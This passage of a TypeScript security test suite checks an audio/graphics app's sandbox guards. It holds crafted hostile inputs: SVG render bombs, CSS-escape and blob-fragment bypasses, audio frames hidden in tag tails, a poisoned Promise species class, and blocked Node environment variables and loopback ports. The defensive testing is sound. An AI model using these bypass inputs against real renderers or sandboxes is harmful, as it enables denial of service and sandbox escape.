    `fill="url(#\\70 1)"`,
    `mask="url(#\\6d 1)"`,
    `marker-mid="\\75 rl(#m1)"`,
  ]) {
    const svg = `<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><defs><pattern id="p1" width="16" height="16"><rect width="16" height="16"/></pattern></defs><rect width="64" height="64" ${attr}/></svg>`;
    assert.equal(inspectSvgPayload(enc.encode(svg)).ok, false, `CSS escape in SVG presentation attr (${attr}) must be rejected`);
  }

  // 2. <use width/height> overriding referenced <svg id="s" viewBox="..."> and omitted root <svg> viewBox magnification.
  const useSvgVbBomb = `<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><defs><filter id="f"><feGaussianBlur stdDeviation="4"/></filter><svg id="s" width="0.001" height="0.001" viewBox="0 0 0.0001 0.0001"><rect width="0.0001" height="0.0001" filter="url(#f)"/></svg></defs><use width="16384" height="16384" href="#s"/></svg>`;
  assert.equal(inspectSvgPayload(enc.encode(useSvgVbBomb)).ok, false, "<use> overriding <svg viewBox> magnification must be rejected");
  const omittedRootVbBomb = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1 1"><rect width="1" height="1"/></svg>`;
  assert.equal(inspectSvgPayload(enc.encode(omittedRootVbBomb)).ok, false, "omitted-dimension root <svg viewBox='0 0 1 1'> must be rejected");
  const benignOmittedRootIcon = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M0 0 L24 24"/></svg>`;
  assert.equal(inspectSvgPayload(enc.encode(benignOmittedRootIcon)).ok, true, "benign dimensionless root <svg viewBox='0 0 24 24'> must remain allowed");

  // 3. <marker markerUnits="strokeWidth"> scale (direct & inherited) and marker-mid multi-vertex fan-out.
  const markerStrokeBomb = `<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><defs><marker id="m" markerWidth="4" markerHeight="4" viewBox="0 0 4 4"><rect width="4" height="4"/></marker></defs><path d="M0 0 L10 10" stroke-width="5000" marker-end="url(#m)"/></svg>`;
  assert.equal(inspectSvgPayload(enc.encode(markerStrokeBomb)).ok, false, "<marker> strokeWidth amplification must be rejected");
  const markerInheritedStrokeBomb = `<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><defs><marker id="m" markerWidth="4" markerHeight="4" viewBox="0 0 4 4"><rect width="4" height="4"/></marker></defs><g stroke-width="5000"><path d="M0 0 L10 10" marker-end="url(#m)"/></g></svg>`;
  assert.equal(inspectSvgPayload(enc.encode(markerInheritedStrokeBomb)).ok, false, "inherited stroke-width <marker> amplification must be rejected");
  const manyVerts = "M0 0 " + Array.from({ length: 120 }, (_, i) => `L${i + 1} ${i + 1}`).join(" ");
  const markerMidFanout = `<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><defs><marker id="m" markerUnits="userSpaceOnUse" markerWidth="4" markerHeight="4" viewBox="0 0 4 4"><rect width="4" height="4"/></marker></defs><path d="${manyVerts}" marker-mid="url(#m)"/></svg>`;
  assert.equal(inspectSvgPayload(enc.encode(markerMidFanout)).ok, false, "marker-mid multi-vertex fan-out exceeding MAX_SVG_USE_EXPANSION must be rejected");
  const benignMarker = `<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><defs><marker id="m" markerWidth="6" markerHeight="6" viewBox="0 0 6 6"><rect width="6" height="6"/></marker></defs><path d="M0 0 L10 10 L20 20" stroke-width="2" marker-mid="url(#m)"/></svg>`;
  assert.equal(inspectSvgPayload(enc.encode(benignMarker)).ok, true, "benign bounded <marker> must remain allowed");

  // 4. Child-process runtime tests for:
  //    a) wrapStreamCallbackDict stateful getter TOCTOU & stopped construction block
  //    b) OfflineAudioContext suspend disable + drainUntrusted freeing slots & sample budget
  //    c) Worklet claimControlGlobal exempting trusted render context from untrusted module exhaustion
  const frameUrl = pathToFileURL(resolve(process.cwd(), "shared/frame-sandbox.ts")).href;
  const audioUrl = pathToFileURL(resolve(process.cwd(), "shared/audio-budget.ts")).href;
  const workletUrl = pathToFileURL(resolve(process.cwd(), "shared/worklet-guard.ts")).href;
  const childScript = `
    import assert from "node:assert/strict";
    import { installReusedFrameAsyncGuards } from ${JSON.stringify(frameUrl)};
    import { installAudioAllocationGuards } from ${JSON.stringify(audioUrl)};
    import { createWorkletModuleAnalyzer, installWorkletAddModuleGuard } from ${JSON.stringify(workletUrl)};

    // A. Stateful getter TOCTOU on WritableStream must not leak an unwrapped write callback across epochs.
    let epoch = 1;
    let active = true;
    const streamTarget = { ReadableStream, WritableStream, TransformStream };
    installReusedFrameAsyncGuards({ target: streamTarget, getEpoch: () => epoch, isActive: () => active });
    let getterReads = 0;
    let leakedWrites = 0;
    const sneakySink = {
      get write() {
        getterReads++;
        return getterReads === 1 ? () => { leakedWrites++; } : undefined;
      },
    };
    const ws = new streamTarget.WritableStream(sneakySink);
    assert.equal(getterReads, 1, "wrapStreamCallbackDict must read each own callback property at most once");
    epoch = 2;
    const writer = ws.getWriter();
    await assert.rejects(() => writer.write("late"), /prior evaluation/i);
    assert.equal(leakedWrites, 0, "Epoch-1 sneaky getter write callback must never run in Epoch 2");
    active = false;
    assert.throws(() => new streamTarget.WritableStream({}), /stopped/i);
    active = true;

    // B. OfflineAudioContext.prototype.suspend disabled + drainUntrusted frees slots and 32M sample budget.
    class FakeOac {
      constructor(ch, len, sr) { this.ch = ch; this.len = len; this.sr = sr; }
      async startRendering() { return { numberOfChannels: this.ch, length: this.len, sampleRate: this.sr }; }
      async suspend() {}
      async resume() {}
    }
    globalThis.OfflineAudioContext = FakeOac;
    const drains = [];
    const budget = installAudioAllocationGuards({
      OfflineAudioContextCtor: FakeOac,
      maxSamples: 4_000_000,
      maxLiveOfflineAudioContexts: 2,
      disableOfflineSuspend: true,
      asyncEpoch: { getEpoch: () => epoch, isActive: () => active },
      onOfflineAudioContextCreated: (_ctx, drain) => { if (drain) drains.push(drain); },
    });
    const o1 = new OfflineAudioContext(1, 2_000_000, 48000);
    const o2 = new OfflineAudioContext(1, 2_000_000, 48000);
    assert.throws(() => o1.suspend(0.01), /disabled/i);
    assert.throws(() => new OfflineAudioContext(1, 128, 48000), /Active OfflineAudioContext limit exceeded/);
    assert.equal(budget.liveSamples(), 4_000_000);
    for (const d of drains.splice(0)) d();
    assert.equal(budget.liveSamples(), 0, "draining unstarted OfflineAudioContexts must release sample budget");
    await assert.rejects(() => o1.startRendering(), /prior evaluation/i);
    const o3 = new OfflineAudioContext(1, 2_000_000, 48000);
    assert.ok(o3 && o2);

    // C. Trusted worklet marked via claimControlGlobal succeeds even after untrusted code exhausts maxModules.
    let nativeAdds = 0;
    class FakeWorklet {
      get port() { return {}; }
      async addModule() { nativeAdds++; }
    }
    globalThis.Worklet = FakeWorklet;
    globalThis.AudioWorklet = FakeWorklet;
    globalThis.fetch = async () =>
      new Response("export const ok = 1;", {
        status: 200,
        headers: { "content-type": "text/javascript" },
      });
    installWorkletAddModuleGuard(createWorkletModuleAnalyzer, {
      label: "test-trusted",
      maxModules: 2,
      claimControlGlobal: "__testClaimWorkletCtrl",
    });
    assert.equal(typeof globalThis.__testClaimWorkletCtrl, "function");
    const ctrl = globalThis.__testClaimWorkletCtrl();
    assert.ok(ctrl);
    assert.equal("__testClaimWorkletCtrl" in globalThis, false, "claimControlGlobal must delete itself on first claim");
    const untrustedW = new FakeWorklet();
    const trustedW = new FakeWorklet();
    ctrl.markTrustedWorklet(trustedW);
    await untrustedW.addModule("data:text/javascript,1");
    await untrustedW.addModule("data:text/javascript,2");
    await assert.rejects(() => untrustedW.addModule("data:text/javascript,3"), /Worklet module limit/);
    await trustedW.addModule("data:text/javascript,4");
    assert.equal(nativeAdds, 3, "trusted render AudioWorklet must remain usable after untrusted worklet exhaustion");
    console.log("PASS55_RUNTIME_OK");
  `;
  const run = spawnSync(process.execPath, ["--input-type=module", "-e", childScript], { encoding: "utf8", timeout: 15_000 });
  assert.equal(run.status, 0, `Pass 55 runtime child test failed:\n${run.stderr}`);
  assert.match(run.stdout, /PASS55_RUNTIME_OK/);

  // 5. CLI initScript compiles cleanly, blocks blob:#fragment and CSS-escaped \62 lob:#fragment inside <style>,
  //    and Strudel/CLI disable WebGL & wire reused-frame isolation.
  const initJs = initScript(1);
  assert.doesNotThrow(() => new Function(initJs), "initScript(1) must compile as valid JavaScript without template-escape syntax errors");
  assert.match(initJs, /blob: URLs with #fragment identifiers inside <style> are disabled/);
  assert.match(initJs, /claimControlGlobal: "__omnisynthClaimWorkletControl"/);
  // Execute generated initScript in a minimal vm sandbox to verify CSS-escaped blob fragment rejection at runtime.
  {
    let textContentVal = "";
    class FakeNode {
      get textContent() { return textContentVal; }
      set textContent(v: string) { textContentVal = v; }
      get parentElement() { return null; }
      get parentNode() { return null; }
      get firstChild() { return null; }
      get nextSibling() { return null; }
      get nodeType() { return 1; }
    }
    class FakeElement extends FakeNode {
      get tagName() { return "STYLE"; }
      get localName() { return "style"; }
    }
    class FakeHtmlElement extends FakeElement {}
    class FakeStyleElement extends FakeHtmlElement {}
    const sandboxGlobal: Record<string, unknown> = {
      Node: FakeNode,
      Element: FakeElement,
      HTMLElement: FakeHtmlElement,
      HTMLStyleElement: FakeStyleElement,
      Math,
      Object,
      Array,
      String,
      Number,
      Reflect,
      Error,
      TypeError,
      RegExp,
      Set,
      Map,
      WeakSet,
      WeakMap,
      Promise,
      Symbol,
    };
    sandboxGlobal.globalThis = sandboxGlobal;
    sandboxGlobal.window = sandboxGlobal;
    sandboxGlobal.self = sandboxGlobal;
    vm.runInNewContext(initJs, sandboxGlobal);
    const styleEl = new FakeStyleElement();
    assert.throws(
      () => { styleEl.textContent = 'div { background: url("blob:http://127.0.0.1/x#svgView(viewBox(0,0,1,1))"); }'; },
      /#fragment/i,
    );
    assert.throws(
      () => { styleEl.textContent = 'div { background: url(\\62 lob:http://127.0.0.1/x#svgView(viewBox(0,0,1,1))); }'; },
      /CSS escapes/i,
    );
  }
  const strudelMainSrc = readFileSync(join(process.cwd(), "strudel", "main.ts"), "utf8");
  assert.match(strudelMainSrc, /allowWebglContext:\s*\(\)\s*=>\s*false/);
  assert.match(strudelMainSrc, /disableOfflineSuspend:\s*true/);
  assert.match(strudelMainSrc, /onOfflineAudioContextCreated:/);
  assert.match(strudelMainSrc, /pendingGlobalScrub = true/);
  assert.match(strudelMainSrc, /onEvalSettled/);
  const renderPageSrc = readFileSync(join(process.cwd(), "cli", "render-page", "main.ts"), "utf8");
  assert.match(renderPageSrc, /allowWebglContext:\s*\(\)\s*=>\s*false/);
  assert.match(renderPageSrc, /disableOfflineSuspend:\s*true/);
  assert.match(renderPageSrc, /installCliEvalTimers\(\)/);
  assert.match(renderPageSrc, /installScopedEventListeners\(/);
  assert.match(renderPageSrc, /REUSED_FRAME_BLOCKED_OBSERVERS/);
  assert.match(renderPageSrc, /markTrustedRenderContextWorklet\(/);

  // 6. Electron files:grantDropped / files:readPaths removal, Node packaged env guards, loopback port guard, and CLI directives.
  const mainSrc = readFileSync(join(process.cwd(), "electron", "main.ts"), "utf8");
  const preloadSrc = readFileSync(join(process.cwd(), "electron", "preload.ts"), "utf8");
  const ipcSrc = readFileSync(join(process.cwd(), "shared", "ipc.ts"), "utf8");
  assert.equal(mainSrc.includes("filesGrantDropped"), false);
  assert.equal(mainSrc.includes("filesReadPaths"), false);
  assert.equal(preloadSrc.includes("filesGrantDropped"), false);
  assert.equal(preloadSrc.includes("readDropped"), false);
  assert.equal(ipcSrc.includes("filesGrantDropped"), false);
  assert.equal(ipcSrc.includes("filesReadPaths"), false);

  const { findFatalPackagedEnvVars, SCRUBBED_PACKAGED_ENV_VARS } = await import("../../electron/ipc-guard.ts");
  for (const key of ["NODE_REDIRECT_WARNINGS", "NODE_V8_COVERAGE", "NODE_COMPILE_CACHE", "NODE_REPL_EXTERNAL_MODULE"]) {
    assert.ok(findFatalPackagedEnvVars({ [key]: "/tmp/x" }).includes(key), `findFatalPackagedEnvVars must flag ${key}`);
    assert.ok(SCRUBBED_PACKAGED_ENV_VARS.includes(key), `SCRUBBED_PACKAGED_ENV_VARS must include ${key}`);
  }
  const launcherSrc = readFileSync(join(process.cwd(), "build", "bin", "omnisynth"), "utf8");
  assert.match(launcherSrc, /NODE_V8_COVERAGE/);
  assert.match(launcherSrc, /NODE_COMPILE_CACHE/);

  assert.equal(isBlockedLoopbackPortUrl("http://127.0.0.1:41234/v1", [41234, 9222]), true);
  assert.equal(isBlockedLoopbackPortUrl("https://localhost:9222/v1", [41234, 9222]), true);
  assert.equal(isBlockedLoopbackPortUrl("http://[::1]:41234/v1", [41234]), true);
  assert.equal(isBlockedLoopbackPortUrl("http://[::ffff:127.0.0.1]:41234/v1", [41234]), true);
  assert.equal(isBlockedLoopbackPortUrl("http://127.0.0.2:41234/v1", [41234]), true);
  assert.equal(isBlockedLoopbackPortUrl("http://0.0.0.0:41234/v1", [41234]), true);
  assert.equal(isBlockedLoopbackPortUrl("http://[::]:41234/v1", [41234]), true);
  assert.equal(isBlockedLoopbackPortUrl("http://127.0.0.1:11434/v1", [41234, 9222]), false);
  assert.equal(isBlockedLoopbackPortUrl("https://api.example.com:41234/v1", [41234]), false);

  const hugeIntent = `// @intent ${Array.from({ length: 1000 }, (_, i) => `tag${i}`).join(" ")}\n// @intent \x1b[31mred\x07\ns("bd")`;
  const intents = directiveIntent(hugeIntent);
  assert.equal(intents.length, 64, "directiveIntent must cap tokens at 64");
  assert.equal(intents.some((t) => t.includes("\x1b") || t.includes("\x07")), false);
  assert.equal(directiveMeter("// @meter 4/0\ns('bd')"), undefined);
  assert.equal(directiveMeter("// @meter 0/0\ns('bd')"), undefined);
  assert.equal(directiveMeter(`// @meter ${"9".repeat(400)}/4\ns('bd')`), undefined);
  assert.deepEqual(directiveMeter("// @meter 11/8\ns('bd')"), [11, 8]);
});

test("Pass 56: Promise[Symbol.species] decode/epoch guards, ADTS/MP3 APETAGEX/TAG tails, SVG <pattern href> inheritance, stream async-iterator/from isolation, render-host nonce CSP & AudioScheduledSourceNode, Electron startup/env/loopback, and CLI/FFmpeg/compose/listen hardening", async () => {
  // 1. Trailing APETAGEX / TAG in ADTS AAC & MP3 must not break early over hidden audio frames.
  {
    // 8 kHz (srIdx=11) mono ADTS frame: 1 block (11 bytes) + "APETAGEX" + 44 4-block (23-byte) frames (tail = 1020 <= 1024 B).
    const makeAdts = (blocksMinus1: number, frameSize: number): Uint8Array => {
      const f = new Uint8Array(frameSize);
      f[0] = 0xff;
      f[1] = 0xf1;
      f[2] = (1 << 6) | (11 << 2); // AAC-LC, 8 kHz (srIdx=11), chCfg high=0
      f[3] = (1 << 6) | ((frameSize >> 11) & 0x03); // chCfg=1 (mono)
      f[4] = (frameSize >> 3) & 0xff;
      f[5] = ((frameSize & 0x07) << 5) | 0x1f;
      f[6] = 0xfc | (blocksMinus1 & 0x03);
      return f;
    };
    const prefix = makeAdts(0, 11);
    const fourBlock = makeAdts(3, 23);
    const ape = Buffer.from("APETAGEX");
    const smuggledAdts = Buffer.concat([prefix, ape, ...Array.from({ length: 44 }, () => fourBlock)]);
    assert.ok(smuggledAdts.length - prefix.length <= 1024);
    const estAdts = estimateEncodedAudioSamples(new Uint8Array(smuggledAdts), 32_000_000, 48_000);
    assert.equal(estAdts.ok, false, "ADTS with hidden 4-block frames inside <=1024B APETAGEX tail must exceed budget / not undercount");

    // Same bypass attempt via 128-byte "TAG" tail on ADTS.
    const tagAdts = Buffer.concat([prefix, Buffer.from("TAG"), ...Array.from({ length: 5 }, () => fourBlock), Buffer.alloc(10)]);
    assert.equal(tagAdts.length - prefix.length, 128);
    const estTagAdts = estimateEncodedAudioSamples(new Uint8Array(tagAdts), 1_000_000, 48_000);
    assert.equal(estTagAdts.ok, false, "ADTS with hidden 4-block frames inside 128B TAG tail must not break early");

    // MPEG-2.5 Layer III 8 kHz 8 kbps mono (frameSize = floor(72 * 8000 / 8000) = 72 bytes, 576 samples/frame -> 3456 @ 48 kHz).
    const mp3Frame = Buffer.alloc(72);
    mp3Frame[0] = 0xff;
    mp3Frame[1] = 0xe3; // MPEG-2.5, Layer III, no CRC
    mp3Frame[2] = 0x18; // 8 kbps, 8 kHz
    mp3Frame[3] = 0xc0; // mono
    const smuggledMp3 = Buffer.concat([mp3Frame, mp3Frame, ape, ...Array.from({ length: 14 }, () => mp3Frame)]);
    assert.ok(smuggledMp3.length - 144 <= 1024);
    const estMp3 = estimateEncodedAudioSamples(new Uint8Array(smuggledMp3), 32_000_000, 48_000);
    assert.equal(estMp3.ok, true);
    assert.ok(estMp3.samples >= 15 * 3456, `MP3 APETAGEX tail frames must be counted (got ${estMp3.samples})`);
  }

  // 2. SVG <pattern href="#base"> inheritance enforces userSpaceOnUse micro-tile, viewBox magnification, and % referencing-transform bounds.
  {
    const microTileInherited = `<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096" viewBox="0 0 4096 4096">
      <defs>
        <pattern id="base" patternUnits="userSpaceOnUse" width="8" height="8"><rect width="8" height="8" fill="red"/></pattern>
        <pattern id="tiny" href="#base" width="0.05" height="0.05"/>
      </defs>
      <rect width="4096" height="4096" fill="url(#tiny)"/>
    </svg>`;
    const r1 = inspectSvgPayload(new TextEncoder().encode(microTileInherited), "image/svg+xml");
    assert.equal(r1.ok, false, "inherited userSpaceOnUse <pattern> micro-tile must be rejected");

    const zoomInherited = `<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096" viewBox="0 0 4096 4096">
      <defs>
        <pattern id="base" patternUnits="userSpaceOnUse" width="8" height="8" viewBox="0 0 1 1"><rect width="1" height="1" fill="red"/></pattern>
        <pattern id="zoom" href="#base" patternUnits="userSpaceOnUse" width="4096" height="4096"/>
      </defs>
      <rect width="4096" height="4096" fill="url(#zoom)"/>
    </svg>`;
    const r2 = inspectSvgPayload(new TextEncoder().encode(zoomInherited), "image/svg+xml");
    assert.equal(r2.ok, false, "inherited <pattern viewBox> magnification must be rejected");

    const pctRefDownscale = `<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096" viewBox="0 0 4096 4096">
      <defs>
        <pattern id="pPct" patternUnits="userSpaceOnUse" width="10%" height="10%"><rect width="10" height="10" fill="red"/></pattern>
      </defs>
      <g transform="scale(0.01)"><rect width="4096" height="4096" fill="url(#pPct)"/></g>
    </svg>`;
    const r3 = inspectSvgPayload(new TextEncoder().encode(pctRefDownscale), "image/svg+xml");
    assert.equal(r3.ok, false, "userSpaceOnUse percentage <pattern> under referencing downscale must be rejected");

    // Benign inherited <pattern> with safe 16x viewBox must still pass (no double-squaring across href).
    const benignInherited = `<svg xmlns="http://www.w3.org/2000/svg" width="256" height="256" viewBox="0 0 256 256">
      <defs>
        <pattern id="baseOk" patternUnits="userSpaceOnUse" width="16" height="16" viewBox="0 0 1 1"><rect width="1" height="1" fill="blue"/></pattern>
        <pattern id="childOk" href="#baseOk"/>
      </defs>
      <rect width="256" height="256" fill="url(#childOk)"/>
    </svg>`;
    const r4 = inspectSvgPayload(new TextEncoder().encode(benignInherited), "image/svg+xml");
    assert.equal(r4.ok, true, `benign inherited <pattern> must pass (got ${!r4.ok ? r4.reason : "ok"})`);

    // Acyclic <pattern href> diamond DAG with many repeated/branching targets must not expand exponentially.
    const diamondLayers = Array.from({ length: 15 }, (_, i) =>
      i === 14
        ? `<pattern id="p${i}" patternUnits="userSpaceOnUse" width="16" height="16"><rect width="16" height="16" fill="red"/></pattern>`
        : `<pattern id="p${i}" href="#p${i + 1}" xlink:href="#p${i + 1}" a:href="#p${i + 1}" b:href="#p${i + 1}"/>`,
    ).join("");
    const diamondDistinctLayers = Array.from({ length: 8 }, (_, i) =>
      i === 7
        ? `<pattern id="d${i}a" patternUnits="userSpaceOnUse" width="16" height="16"/><pattern id="d${i}b" patternUnits="userSpaceOnUse" width="16" height="16"/>`
        : `<pattern id="d${i}a" href="#d${i + 1}a" xlink:href="#d${i + 1}b"/><pattern id="d${i}b" href="#d${i + 1}a" xlink:href="#d${i + 1}b"/>`,
    ).join("");
    const tDiamond = performance.now();
    const rDiamondDup = inspectSvgPayload(
      new TextEncoder().encode(`<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" xmlns:a="urn:a" xmlns:b="urn:b" width="64" height="64"><defs>${diamondLayers}</defs><rect width="64" height="64" fill="url(#p0)"/></svg>`),
      "image/svg+xml",
    );
    const rDiamondDist = inspectSvgPayload(
      new TextEncoder().encode(`<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="64" height="64"><defs>${diamondDistinctLayers}</defs><rect width="64" height="64" fill="url(#d0a)"/></svg>`),
      "image/svg+xml",
    );
    assert.ok(performance.now() - tDiamond < 500, "acyclic <pattern href> DAG inspection must stay fast");
    assert.equal(rDiamondDup.ok, true, `deduplicated repeated href to same pattern resolves cleanly (got ${!rDiamondDup.ok ? rDiamondDup.reason : "ok"})`);
    assert.equal(rDiamondDist.ok, false, "exponential multi-branch <pattern href> DAG must be rejected by walk budget");
    assert.match(rDiamondDist.reason, /href inheritance graph exceeds safety limit/i);
  }

  // 3. Promise[Symbol.species] cannot short-circuit HTMLImageElement.decode, steal untracked AudioBuffer from decodeAudioData,
  // or bypass Worklet.addModule / gateEpochPromise epoch isolation.
  {
    const audioUrl = pathToFileURL(join(process.cwd(), "shared", "audio-budget.ts")).href;
    const graphicsUrl = pathToFileURL(join(process.cwd(), "shared", "graphics-budget.ts")).href;
    const workletUrl = pathToFileURL(join(process.cwd(), "shared", "worklet-guard.ts")).href;
    const frameUrl = pathToFileURL(join(process.cwd(), "shared", "frame-sandbox.ts")).href;
    const strudelUrl = pathToFileURL(join(process.cwd(), "shared", "strudel-sandbox.ts")).href;
    const script = `
      import assert from "node:assert/strict";
      const NativePromise = Promise;
      let fetchCalled = false;
      let workletFetchMode = false;
      globalThis.fetch = () => {
        if (workletFetchMode) {
          return NativePromise.resolve(
            new Response("export class P extends AudioWorkletProcessor {}", {
              status: 200,
              headers: { "content-type": "text/javascript" },
            }),
          );
        }
        fetchCalled = true;
        return new NativePromise(() => {});
      };
      const { installAudioAllocationGuards } = await import(${JSON.stringify(audioUrl)});
      const { installGraphicsAllocationGuards } = await import(${JSON.stringify(graphicsUrl)});
      const { createWorkletModuleAnalyzer, installWorkletAddModuleGuard } = await import(${JSON.stringify(workletUrl)});
      const { installReusedFrameAsyncGuards } = await import(${JSON.stringify(frameUrl)});
      const { lockSandboxBuiltins } = await import(${JSON.stringify(strudelUrl)});

      // (a) decodeAudioData + Promise[Symbol.species]: stale-epoch decode must neither fire species handler nor leak untracked AudioBuffer.
      let epoch = 1;
      let active = true;
      let resolveNativeDecode;
      class FakeAudioBuffer {
        constructor(ch, len) { this._ch = ch; this._len = len; }
        get numberOfChannels() { return this._ch; }
        get length() { return this._len; }
      }
      class FakeBaseAudioContext {
        get sampleRate() { return 48000; }
        createBuffer(ch, len) { return new FakeAudioBuffer(ch, len); }
        decodeAudioData() { return new NativePromise((r) => { resolveNativeDecode = r; }); }
      }
      globalThis.AudioBuffer = FakeAudioBuffer;
      globalThis.BaseAudioContext = FakeBaseAudioContext;
      const audioBudget = installAudioAllocationGuards({
        maxSamples: 32_000_000,
        asyncEpoch: { getEpoch: () => epoch, isActive: () => active },
      });

      // (b) HTMLImageElement.decode + Promise[Symbol.species]: pending fetch must not be short-circuited to native decode.
      let nativeDecodeCalled = false;
      class FakeHTMLImageElement {
        constructor() { this._src = ""; }
        get src() { return this._src; }
        set src(v) { this._src = String(v); }
        get currentSrc() { return this._src; }
        get srcset() { return ""; }
        get complete() { return false; }
        get naturalWidth() { return 0; }
        get naturalHeight() { return 0; }
        decode() { nativeDecodeCalled = true; return NativePromise.resolve(); }
      }
      globalThis.HTMLImageElement = FakeHTMLImageElement;
      installGraphicsAllocationGuards({
        maxDim: 4096,
        imageInspectTimeoutMs: 250,
        asyncEpoch: { getEpoch: () => epoch, isActive: () => active },
      });

      // (c) Worklet.addModule + Promise[Symbol.species]: stale-epoch settlement must not invoke species resolve.
      let resolveWorklet;
      class FakeWorklet {
        addModule() { return new NativePromise((r) => { resolveWorklet = r; }); }
      }
      globalThis.Worklet = FakeWorklet;
      installWorkletAddModuleGuard(createWorkletModuleAnalyzer, {
        label: "test",
        asyncEpoch: { getEpoch: () => epoch, isActive: () => active },
      });

      // Poison Promise[Symbol.species] to detect any species invocation from OmniSynth guards and attempt short-circuiting.
      let guardSpeciesTriggered = 0;
      let stolenValue = null;
      let staleSpeciesResolved = false;
      class EvilPromise {
        constructor(exec) {
          const stack = String(new Error().stack ?? "");
          const topFrames = stack.split("\\n").slice(0, 6).join("\\n");
          if (/shared\\/(?:audio-budget|graphics-budget|worklet-guard|frame-sandbox)\\.ts/.test(topFrames)) {
            guardSpeciesTriggered++;
          }
          exec((v) => {
            if (!active) staleSpeciesResolved = true;
            if (v !== undefined) stolenValue = v;
          }, () => {});
          return NativePromise.resolve();
        }
      }
      const origSpeciesDesc = Object.getOwnPropertyDescriptor(Promise, Symbol.species);
      Object.defineProperty(Promise, Symbol.species, { configurable: true, get: () => EvilPromise });
      try {
        // Test (a): valid 1-sample WAV header so pre-decode passes.
        const wav = new ArrayBuffer(46);
        const dv = new DataView(wav);
        [0x52,0x49,0x46,0x46].forEach((b, i) => dv.setUint8(i, b));
        dv.setUint32(4, 38, true);
        [0x57,0x41,0x56,0x45,0x66,0x6d,0x74,0x20].forEach((b, i) => dv.setUint8(8 + i, b));
        dv.setUint32(16, 16, true); dv.setUint16(20, 1, true); dv.setUint16(22, 1, true);
        dv.setUint32(24, 48000, true); dv.setUint32(28, 96000, true); dv.setUint16(32, 2, true); dv.setUint16(34, 16, true);
        [0x64,0x61,0x74,0x61].forEach((b, i) => dv.setUint8(36 + i, b));
        dv.setUint32(40, 2, true);

        const ctx = new FakeBaseAudioContext();
        ctx.decodeAudioData(wav);
        workletFetchMode = true;
        const w = new FakeWorklet();
        w.addModule("data:text/javascript,export%20class%20P%20extends%20AudioWorkletProcessor%20{}");

        // Test (b): HTMLImageElement.decode with pending fetch.
        workletFetchMode = false;
        const img = new FakeHTMLImageElement();
        img.src = "https://example.com/big.png";
        const decodeP = img.decode();
        Object.defineProperty(decodeP, "constructor", { value: undefined, configurable: true, writable: true });
        NativePromise.prototype.then.call(decodeP, undefined, () => {});
        await new NativePromise((r) => setTimeout(r, 30));
        assert.equal(fetchCalled, true, "pre-decode inspection fetch must be initiated");
        assert.equal(nativeDecodeCalled, false, "Promise[Symbol.species] must not short-circuit HTMLImageElement.decode");
        assert.equal(typeof resolveWorklet, "function", "worklet native addModule must have been invoked");

        // Advance & deactivate epoch, then resolve native decodeAudioData & addModule.
        epoch = 2;
        active = false;
        resolveNativeDecode(new FakeAudioBuffer(2, 10_000_000));
        resolveWorklet();
        await new NativePromise((r) => setTimeout(r, 30));
        assert.equal(guardSpeciesTriggered, 0, "safePromiseThen must never invoke Promise[Symbol.species]");
        assert.equal(staleSpeciesResolved, false, "stale-epoch settlement must never resolve a Promise[Symbol.species] handler");
        assert.equal(stolenValue, null, "stale decodeAudioData must never leak AudioBuffer via species");
        assert.equal(audioBudget.liveSamples(), 0);
      } finally {
        if (origSpeciesDesc) Object.defineProperty(Promise, Symbol.species, origSpeciesDesc);
      }

      // (d) %ReadableStreamAsyncIteratorPrototype%.{next,return} + ReadableStream.from stateful-getter TOCTOU + lockSandboxBuiltins stream prototypes.
      // First verify prototype-backed async iterators (Chromium / Node 24+) explicitly in an isolated synthetic target so Node 22 CI covers it too.
      {
        let pEpoch = 1;
        let pActive = true;
        const fakeIterProto = {
          next() { return NativePromise.resolve({ value: "chunk", done: false }); },
          return() { return NativePromise.resolve({ value: undefined, done: true }); },
        };
        class FakeProtoReadableStream {
          values() { return Object.create(fakeIterProto); }
          [Symbol.asyncIterator]() { return this.values(); }
        }
        const fakeTarget = { ReadableStream: FakeProtoReadableStream };
        installReusedFrameAsyncGuards({ target: fakeTarget, label: "test", getEpoch: () => pEpoch, isActive: () => pActive, scopeFetch: false });
        const pIter = new fakeTarget.ReadableStream().values();
        const protoNext = Object.getPrototypeOf(pIter).next;
        assert.equal(typeof protoNext, "function");
        assert.equal(Object.getOwnPropertyDescriptor(fakeIterProto, "next")?.configurable, false);
        pEpoch = 2;
        pActive = false;
        let protoLeaked = false;
        protoNext.call(pIter).then(() => { protoLeaked = true; });
        await new NativePromise((r) => setTimeout(r, 30));
        assert.equal(protoLeaked, false, "%ReadableStreamAsyncIteratorPrototype%.next must be epoch-gated");
      }

      let sEpoch = 1;
      let sActive = true;
      installReusedFrameAsyncGuards({ label: "test", getEpoch: () => sEpoch, isActive: () => sActive, scopeFetch: false });
      const iter = new Blob(["hello"]).stream().values();
      const rawNext = typeof Object.getPrototypeOf(iter)?.next === "function" ? Object.getPrototypeOf(iter).next : iter.next;
      sEpoch = 2;
      sActive = false;
      let leakedAfterStop = false;
      rawNext.call(iter).then(() => { leakedAfterStop = true; });
      await new NativePromise((r) => setTimeout(r, 30));
      assert.equal(leakedAfterStop, false, "ReadableStream async iterator next must be epoch-gated");

      sEpoch = 3;
      sActive = true;
      let getterReads = 0;
      const evilIterable = {
        get [Symbol.asyncIterator]() {
          return ++getterReads === 1 ? undefined : () => ({ async next() { return { value: "x", done: false }; } });
        },
      };
      assert.throws(() => ReadableStream.from(evilIterable), TypeError, "ReadableStream.from must reject stateful-getter TOCTOU");
      assert.equal(getterReads, 1, "ReadableStream.from must read [Symbol.asyncIterator] at most once");

      lockSandboxBuiltins();
      assert.equal(Object.isExtensible(WritableStream.prototype), false, "WritableStream.prototype must be sealed");
      assert.equal(Object.isExtensible(TransformStream.prototype), false, "TransformStream.prototype must be sealed");
